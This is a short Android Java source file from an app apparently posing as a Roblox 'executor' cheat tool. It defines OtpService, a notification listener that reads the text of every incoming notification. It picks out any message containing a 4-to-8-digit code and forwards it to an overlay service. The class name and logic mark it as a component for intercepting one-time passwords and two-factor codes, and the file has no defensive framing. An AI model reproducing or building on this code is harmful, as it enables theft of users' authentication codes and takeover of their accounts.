package com.roblox.executor;

import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

public class OtpService extends NotificationListenerService {
    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        if (sbn == null) return;
        Bundle extra = sbn.getNotification().extras;
        if (extra == null) return;
        CharSequence text = extra.getCharSequence("android.text");
        if (text == null) return;
        String s = text.toString();
        if (s.matches(".*\\d{4,8}.*")) {
            Intent i = new Intent(this, OverlayService.class);
            i.putExtra("otp", s);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
            else startService(i);
        }
    }
}
